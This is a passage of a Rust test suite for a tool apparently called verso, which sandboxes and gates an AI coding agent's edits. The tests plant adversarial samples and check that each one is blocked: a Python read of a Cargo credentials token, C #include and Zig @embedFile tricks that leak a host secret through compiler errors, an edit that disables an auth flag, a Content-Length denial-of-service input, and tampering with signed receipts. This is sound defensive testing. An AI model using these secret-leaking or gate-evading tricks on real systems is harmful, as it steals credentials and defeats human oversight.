        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_eq!(c_vr, 0, "probe-reject receipt verify failed: {out_vr}\n{err_vr}");
    assert!(
        out_vr.contains("auth=HMAC_OK") && out_vr.contains("verdict=REJECT"),
        "{out_vr}"
    );

    // 2. Clean agent edit passes scope + probe and applies cleanly!
    let good_cmd = r#"cat > src/math.c <<'EOF'
#include "math.h"
int32_t safe_ceil(int32_t a, int32_t b) {
    if (a < 0 || b <= 0) return -1;
    if (a == 0) return 0;
    return (a - 1) / b + 1; /* verified clean */
}
EOF
"#;
    let (c_ok, out_ok, err_ok) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        probe_only_manifest.to_str().unwrap(),
        "--probe",
        "--probe-strict",
        "--apply",
        "--",
        "/bin/sh",
        "-c",
        good_cmd,
    ]);
    assert_eq!(
        c_ok, 0,
        "probe-only manifest MUST accept clean edit!\nstdout:\n{out_ok}\nstderr:\n{err_ok}"
    );
    assert!(out_ok.contains("profiles: none"), "{out_ok}");
    assert!(out_ok.contains("[PASS] c"), "{out_ok}");
    assert!(fs::read_to_string(repo.join("src/math.c"))
        .unwrap()
        .contains("verified clean"));

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_cargo_credentials_blocked_and_probe_compiles_sandboxed() {
    let root = tmp_dir("cargo_creds_and_cc_sb");
    let (repo, manifest) = setup_c_repo(&root);

    // 1. Fake CARGO_HOME with credentials.toml: caged agent must NOT be able to read credentials.toml
    let fake_cargo = root.join("fake_cargo");
    fs::create_dir_all(fake_cargo.join("bin")).unwrap();
    let cred_file = fake_cargo.join("credentials.toml");
    fs::write(&cred_file, "[registry]\ntoken = \"cio_TOP_SECRET_CARGO_TOKEN_777\"\n").unwrap();

    let py_check = format!(
        r#"import pathlib, sys
try:
    s = pathlib.Path({cred:?}).read_text()
    sys.stderr.write("CRED_RESULT=" + ("LEAKED" if "cio_TOP_SECRET_CARGO_TOKEN_777" in s else "EMPTY") + "\n")
except Exception:
    sys.stderr.write("CRED_RESULT=BLOCKED\n")
pathlib.Path("src/math.c").write_text(
    '#include "math.h"\nint32_t safe_ceil(int32_t a, int32_t b) {{\n'
    '    if (a < 0 || b <= 0) return -1;\n'
    '    if (a == 0) return 0;\n'
    '    return (a - 1) / b + 1; /* cred-check */\n'
    '}}\n'
)
"#,
        cred = cred_file.to_string_lossy()
    );
    let (code, stdout, stderr) = run_verso_env(
        &[
            "run",
            "--repo",
            repo.to_str().unwrap(),
            "--manifest",
            manifest.to_str().unwrap(),
            "--",
            "python3",
            "-c",
            &py_check,
        ],
        &[("CARGO_HOME", fake_cargo.to_str().unwrap())],
    );
    assert_eq!(code, 0, "caged run failed:\n{stdout}\n{stderr}");
    assert!(
        stdout.contains("CRED_RESULT=BLOCKED"),
        "Cargo credentials.toml MUST be blocked inside workspace sandbox:\n{stdout}"
    );

    // 2. Host secret outside target dir: C `#include "<secret>"` during `verso probe` MUST NOT leak!
    let secret_dir = root.join("secret_vault");
    fs::create_dir_all(&secret_dir).unwrap();
    let host_secret = secret_dir.join("vault.txt");
    fs::write(&host_secret, "EXFIL_CANARY_987654321_DO_NOT_LEAK\n").unwrap();

    let target_dir = root.join("untrusted_src");
    fs::create_dir_all(&target_dir).unwrap();
    let evil_c = target_dir.join("exfil.c");
    fs::write(
        &evil_c,
        format!(
            "#include \"{}\"\nint f(int x) {{ return x + 1; }}\n",
            host_secret.display()
        ),
    )
    .unwrap();
    let (cc, cout, cerr) = run_verso(&["probe", "--files", evil_c.to_str().unwrap()]);
    assert_ne!(cc, 0, "evil #include should fail build");
    let combined_c = format!("{cout}\n{cerr}");
    assert!(
        !combined_c.contains("EXFIL_CANARY_987654321"),
        "ESCAPE: C compiler leaked host secret into probe diagnostics:\n{combined_c}"
    );

    // 3. Zig `@compileError(@embedFile("<secret>"))` during `verso probe` MUST NOT leak!
    if Command::new("zig")
        .arg("version")
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
    {
        let evil_zig = target_dir.join("exfil.zig");
        fs::write(
            &evil_zig,
            format!(
                "comptime {{ @compileError(@embedFile(\"{}\")); }}\npub fn f(x: i32) i32 {{ return x; }}\n",
                host_secret.display()
            ),
        )
        .unwrap();
        let (zc, zout, zerr) = run_verso(&["probe", "--files", evil_zig.to_str().unwrap()]);
        assert_ne!(zc, 0, "evil @embedFile should fail build");
        let combined_z = format!("{zout}\n{zerr}");
        assert!(
            !combined_z.contains("EXFIL_CANARY_987654321"),
            "ESCAPE: Zig compiler leaked host secret via @embedFile:\n{combined_z}"
        );
    }

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_grandchild_daemon_does_not_hang_and_cli_fails_closed_on_unknown_flags() {
    let root = tmp_dir("pgrp_and_cli");
    let (repo, manifest) = setup_c_repo(&root);

    // 1. Background grandchild holding stdout/stderr open (`sleep 60 &`) must be reaped immediately!
    let t0 = std::time::Instant::now();
    let (code, stdout, stderr) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--",
        "/bin/sh",
        "-c",
        "sleep 60 & echo '#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b){if(a<0||b<=0)return -1;if(a==0)return 0;return (a-1)/b+1;}' > src/math.c",
    ]);
    let elapsed = t0.elapsed();
    assert_eq!(code, 0, "run failed:\n{stdout}\n{stderr}");
    assert!(
        elapsed.as_secs() < 15,
        "process-group cleanup failed: hung for {:?} waiting on background sleep",
        elapsed
    );

    // 2. Misspelled security flags MUST fail closed with exit code 2 (never silently downgraded!)
    let (c1, _, e1) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--git",
        "--sign_key",
        "fake.key",
    ]);
    assert_eq!(c1, 2, "unknown --sign_key flag must fail with exit 2");
    assert!(e1.contains("unknown flag"), "{e1}");

    let (c2, _, e2) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe-stict",
        "--",
        "true",
    ]);
    assert_eq!(c2, 2, "unknown --probe-stict flag must fail with exit 2");
    assert!(e2.contains("unknown flag"), "{e2}");

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_header_only_probe_exec_bit_preserved_and_git_export_ignore() {
    let root = tmp_dir("header_chmod_git");
    let (repo, _) = setup_c_repo(&root);

    // Manifest allowing src/math.h and scripts/run.sh to be edited
    let manifest = root.join("verso_hdr.json");
    fs::write(
        &manifest,
        r#"{
  "schema_version": 1,
  "project": "hdr-test",
  "kind": "c",
  "writable_paths": ["src/math.h", "src/math.c", "scripts/"],
  "read_only_paths": ["src/policy.h", "tests/"],
  "profiles": []
}"#,
    )
    .unwrap();

    // Put UB inside header macro used by src/math.c
    fs::write(
        repo.join("src/math.h"),
        "#include <stdint.h>\n#define CEIL_EXPR(a, b) (((a) - 1) / (b) + 1)\nint32_t safe_ceil(int32_t a, int32_t b);\n",
    )
    .unwrap();
    fs::write(
        repo.join("src/math.c"),
        "#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b) {\n    if (a < 0 || b <= 0) return -1;\n    if (a == 0) return 0;\n    return CEIL_EXPR(a, b);\n}\n",
    )
    .unwrap();

    // 1. Header-only edit introducing UB macro -> verso run --probe --probe-strict MUST catch it!
    let (ch, out_h, err_h) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe",
        "--probe-strict",
        "--",
        "/bin/sh",
        "-c",
        "printf '#include <stdint.h>\\n#define CEIL_EXPR(a, b) (((a) + (b) - 1) / (b))\\nint32_t safe_ceil(int32_t a, int32_t b);\\n' > src/math.h",
    ]);
    assert_ne!(ch, 0, "header-only UB edit must be caught!\n{out_h}\n{err_h}");
    assert!(out_h.contains("[FAULT] c"), "{out_h}");

    // 2. Scope violation (read-only src/policy.h) must reject BEFORE probing!
    let (cs, out_s, _) = run_verso(&[
        "run",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--probe",
        "--",
        "/bin/sh",
        "-c",
        "echo '#define REQUIRE_AUTH 0' > src/policy.h",
    ]);
    assert_ne!(cs, 0);
    assert!(out_s.contains("SCOPE_READ_ONLY:src/policy.h"), "{out_s}");
    assert!(
        !out_s.contains("VERSO CAGE PROBE MATRIX"),
        "scope rejection must short-circuit BEFORE running probes:\n{out_s}"
    );

    // 3. Transactional --apply preserves executable (+x) permissions on scripts!
    fs::create_dir_all(repo.join("scripts")).unwrap();
    let script_p = repo.join("scripts/run.sh");
    fs::write(&script_p, "#!/bin/sh\necho v1\n").unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        fs::set_permissions(&script_p, fs::Permissions::from_mode(0o755)).unwrap();
    }
    let ov_sh = root.join("ov_sh");
    fs::create_dir_all(ov_sh.join("scripts")).unwrap();
    fs::write(ov_sh.join("scripts/run.sh"), "#!/bin/sh\necho v2\n").unwrap();
    let (ca, out_a, err_a) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        ov_sh.to_str().unwrap(),
        "--apply",
    ]);
    assert_eq!(ca, 0, "apply failed:\n{out_a}\n{err_a}");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(&script_p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o755, "transactional apply stripped +x permission bit!");
    }

    // 4. `.gitattributes` `export-ignore` must NOT trigger false SCOPE_READ_ONLY in `--git`!
    fs::write(repo.join(".gitattributes"), "src/policy.h export-ignore\n").unwrap();
    let git = |args: &[&str]| {
        Command::new("git")
            .args(args)
            .current_dir(&repo)
            .env("GIT_AUTHOR_NAME", "T")
            .env("GIT_AUTHOR_EMAIL", "t@e")
            .env("GIT_COMMITTER_NAME", "T")
            .env("GIT_COMMITTER_EMAIL", "t@e")
            .status()
            .unwrap()
            .success()
    };
    assert!(git(&["init", "-q"]));
    assert!(git(&["add", "."]));
    assert!(git(&["commit", "-q", "-m", "init"]));
    fs::write(
        repo.join("src/math.c"),
        "#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b) {\n    if (a < 0 || b <= 0) return -1;\n    if (a == 0) return 0;\n    return CEIL_EXPR(a, b); /* clean edit */\n}\n",
    )
    .unwrap();
    let (cg, out_g, err_g) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--git",
    ]);
    assert_eq!(
        cg, 0,
        ".gitattributes export-ignore caused false scope rejection:\n{out_g}\n{err_g}"
    );

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_probe_upgrades_c_nan_ubsan_ring_rust_bin_py_imports_and_mcp_dos() {
    let root = tmp_dir("probe_upgrades");

    // 1. C floating-point NaN/Inf detection + evolutionary UBSan crash-ring dump (`abort_on_error=1`)
    let c_nan = root.join("nan_test.c");
    fs::write(
        &c_nan,
        "#include <math.h>\ndouble bad_ratio(double a, double b) { return a / b; }\n",
    )
    .unwrap();
    let (cn, out_n, _) = run_verso(&["probe", "--files", c_nan.to_str().unwrap()]);
    assert_ne!(cn, 0, "C NaN/Inf must fail probe:\n{out_n}");
    assert!(out_n.contains("NON_FINITE_OUTPUT"), "{out_n}");

    // Evolutionary UBSan crash behind magic string (triggers inside 20k loop -> abort_on_error=1 dumps ring!)
    let c_evo_ub = root.join("evo_ub.c");
    fs::write(
        &c_evo_ub,
        r#"#include <stdint.h>
#include <stddef.h>
#include <string.h>
int parse_magic_ub(const uint8_t *buf, size_t len) {
    if (!buf || len < 5) return 0;
    if (memcmp(buf, "VERS", 4) == 0 && buf[4] == '!') {
        int32_t x = 2147483647;
        return x + (int32_t)len; /* UBSan signed overflow inside evo loop! */
    }
    return 1;
}
"#,
    )
    .unwrap();
    let repro_ub = root.join("evo_ub_repro.c");
    let (cu, out_u, _) = run_verso(&[
        "probe",
        "--files",
        c_evo_ub.to_str().unwrap(),
        "--repro",
        repro_ub.to_str().unwrap(),
    ]);
    assert_ne!(cu, 0, "evo UBSan must fail:\n{out_u}");
    assert!(
        out_u.contains("verified=true"),
        "UBSan abort_on_error=1 must dump exact evo crash-ring input so repro verifies:\n{out_u}"
    );

    // 2. Binary Rust crate (`src/main.rs`) + 0-arg `pub fn new() -> Self`
    let rs_bin = root.join("bin_crate");
    fs::create_dir_all(rs_bin.join("src")).unwrap();
    fs::write(
        rs_bin.join("Cargo.toml"),
        "[package]\nname = \"bin_probe_test\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    fs::write(
        rs_bin.join("src/main.rs"),
        r#"pub struct Ring { items: Vec<u8> }
impl Ring {
    pub fn new() -> Self { Self { items: Vec::new() } }
    pub fn push(&mut self, v: u8) { self.items.push(v); }
    pub fn pop_first(&mut self) -> u8 { self.items[0] }
}
pub fn main() {}
"#,
    )
    .unwrap();
    let (cr, out_r, err_r) = run_verso(&[
        "probe",
        "--repo",
        rs_bin.to_str().unwrap(),
        "--rust",
        "--files",
        "src/main.rs",
    ]);
    assert_ne!(cr, 0, "binary crate src/main.rs 0-arg new() panic must be caught:\n{out_r}\n{err_r}");
    assert!(out_r.contains("RUST_PANIC") && out_r.contains("Ring::pop_first"), "{out_r}");

    // 3. Python probe with sibling local module import inside Seatbelt
    let py_dir = root.join("py_pkg");
    fs::create_dir_all(&py_dir).unwrap();
    fs::write(py_dir.join("helper.py"), "def scale(x: int) -> int:\n    return x * 2\n").unwrap();
    fs::write(
        py_dir.join("entry.py"),
        "from helper import scale\ndef compute(a: int, b: int = 2) -> int:\n    return scale(a) + b\n",
    )
    .unwrap();
    let (cp, out_p, err_p) = run_verso(&["probe", "--files", py_dir.join("entry.py").to_str().unwrap()]);
    assert_eq!(cp, 0, "Python sibling import inside Seatbelt failed:\n{out_p}\n{err_p}");
    assert!(out_p.contains("PROBE VERDICT: CLEAN"), "{out_p}");

    // 4. MCP server rejects oversized Content-Length DoS and probes mixed-language paths
    let (repo, manifest) = setup_c_repo(&root);
    fs::write(
        repo.join("src/bad_py.py"),
        "def div_zero(a: int, b: int) -> float:\n    return a / b\n",
    )
    .unwrap();
    {
        use std::io::Write;
        let mut child = Command::new(verso_bin())
            .args([
                "mcp",
                "--repo",
                repo.to_str().unwrap(),
                "--manifest",
                manifest.to_str().unwrap(),
            ])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let mut stdin = child.stdin.take().unwrap();
        stdin
            .write_all(b"Content-Length: 999999999999\r\n\r\n")
            .unwrap();
        drop(stdin);
        let out = child.wait_with_output().unwrap();
        assert!(!out.status.success(), "oversized Content-Length must fail cleanly");
        assert!(
            String::from_utf8_lossy(&out.stderr).contains("exceeds maximum"),
            "stderr={}",
            String::from_utf8_lossy(&out.stderr)
        );
    }
    {
        use std::io::{BufRead, BufReader, Write};
        let mut child = Command::new(verso_bin())
            .args([
                "mcp",
                "--repo",
                repo.to_str().unwrap(),
                "--manifest",
                manifest.to_str().unwrap(),
            ])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        let mut stdin = child.stdin.take().unwrap();
        let mut reader = BufReader::new(child.stdout.take().unwrap());
        writeln!(
            stdin,
            r#"{{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{{"name":"verso_probe","arguments":{{"paths":["src/math.c","src/bad_py.py"]}}}}}}"#
        )
        .unwrap();
        stdin.flush().unwrap();
        let mut resp = String::new();
        reader.read_line(&mut resp).unwrap();
        assert!(
            resp.contains("\"isError\":true") && resp.contains("PYTHON_CRASH"),
            "MCP verso_probe must probe ALL languages in mixed paths:\n{resp}"
        );
        drop(stdin);
        let _ = child.wait();
    }

    let _ = fs::remove_dir_all(&root);
}

#[test]
fn adversarial_verify_receipt_binds_diff_and_rejects_post_run_drift() {
    let root = tmp_dir("receipt_diff_binding");
    let (repo, manifest) = setup_c_repo(&root);
    let key_file = root.join("verso.key");
    fs::write(&key_file, "diff-binding-test-hmac-key-v090\n").unwrap();
    let orig_src = fs::read_to_string(repo.join("src/math.c")).unwrap();

    // 1. Accepted & applied patch: valid immediately after apply
    let good_ov = root.join("good_ov");
    fs::create_dir_all(good_ov.join("src")).unwrap();
    let good_src = "#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b) {\n    if (a < 0 || b <= 0) return -1;\n    if (a == 0) return 0;\n    return (int32_t)(((int64_t)a + (int64_t)b - 1) / (int64_t)b);\n}\n";
    fs::write(good_ov.join("src/math.c"), good_src).unwrap();
    let accept_rec = root.join("accept.json");
    let (c_acc, out_acc, err_acc) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        good_ov.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
        "--receipt",
        accept_rec.to_str().unwrap(),
        "--apply",
    ]);
    assert_eq!(c_acc, 0, "valid patch should apply:\n{out_acc}\n{err_acc}");

    let (c_v0, out_v0, err_v0) = run_verso(&[
        "verify-receipt",
        accept_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--repo",
        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_eq!(c_v0, 0, "fresh applied receipt must verify:\n{out_v0}\n{err_v0}");
    assert!(out_v0.contains("repo=MATCHES_CANDIDATE_APPLIED"), "{out_v0}");

    // Attack A: Mutate a single byte of the applied patch after gating
    fs::write(repo.join("src/math.c"), format!("{good_src} ")).unwrap();
    let (c_drift, _, err_drift) = run_verso(&[
        "verify-receipt",
        accept_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--repo",
        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_ne!(c_drift, 0, "post-run 1-byte mutation MUST fail verification");
    assert!(err_drift.contains("REPO_TREE_MISMATCH"), "{err_drift}");

    // Attack B: Revert repo back to base_tree_sha256 while receipt claims applied=true
    fs::write(repo.join("src/math.c"), &orig_src).unwrap();
    let (c_rev, _, err_rev) = run_verso(&[
        "verify-receipt",
        accept_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--repo",
        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_ne!(c_rev, 0, "reverted repo with applied=true receipt MUST fail verification");
    assert!(err_rev.contains("APPLIED_STATE_MISMATCH"), "{err_rev}");

    // Attack C: Rejected patch manually applied to live repo MUST fail verification
    let bad_ov = root.join("bad_ov");
    fs::create_dir_all(bad_ov.join("src")).unwrap();
    let bad_src = "#include \"math.h\"\nint32_t safe_ceil(int32_t a, int32_t b) {\n    (void)a; (void)b;\n    return 999;\n}\n";
    fs::write(bad_ov.join("src/math.c"), bad_src).unwrap();
    let reject_rec = root.join("reject.json");
    let (c_rej, _, _) = run_verso(&[
        "check",
        "--repo",
        repo.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--overlay",
        bad_ov.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
        "--receipt",
        reject_rec.to_str().unwrap(),
    ]);
    assert_ne!(c_rej, 0, "overflow patch must be rejected");
    // Unapplied base repo verifies cleanly against the REJECT receipt
    let (c_rej_ok, out_rej_ok, err_rej_ok) = run_verso(&[
        "verify-receipt",
        reject_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--repo",
        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_eq!(c_rej_ok, 0, "unapplied base should match REJECT receipt:\n{out_rej_ok}\n{err_rej_ok}");
    // Manually applying the rejected diff onto the live repo must fail closed
    fs::write(repo.join("src/math.c"), bad_src).unwrap();
    let (c_rej_bad, _, err_rej_bad) = run_verso(&[
        "verify-receipt",
        reject_rec.to_str().unwrap(),
        "--manifest",
        manifest.to_str().unwrap(),
        "--repo",
        repo.to_str().unwrap(),
        "--sign-key",
        key_file.to_str().unwrap(),
    ]);
    assert_ne!(c_rej_bad, 0, "live repo matching a REJECT candidate MUST fail verification");
    assert!(err_rej_bad.contains("REJECTED_CANDIDATE_APPLIED"), "{err_rej_bad}");

    let _ = fs::remove_dir_all(&root);
}
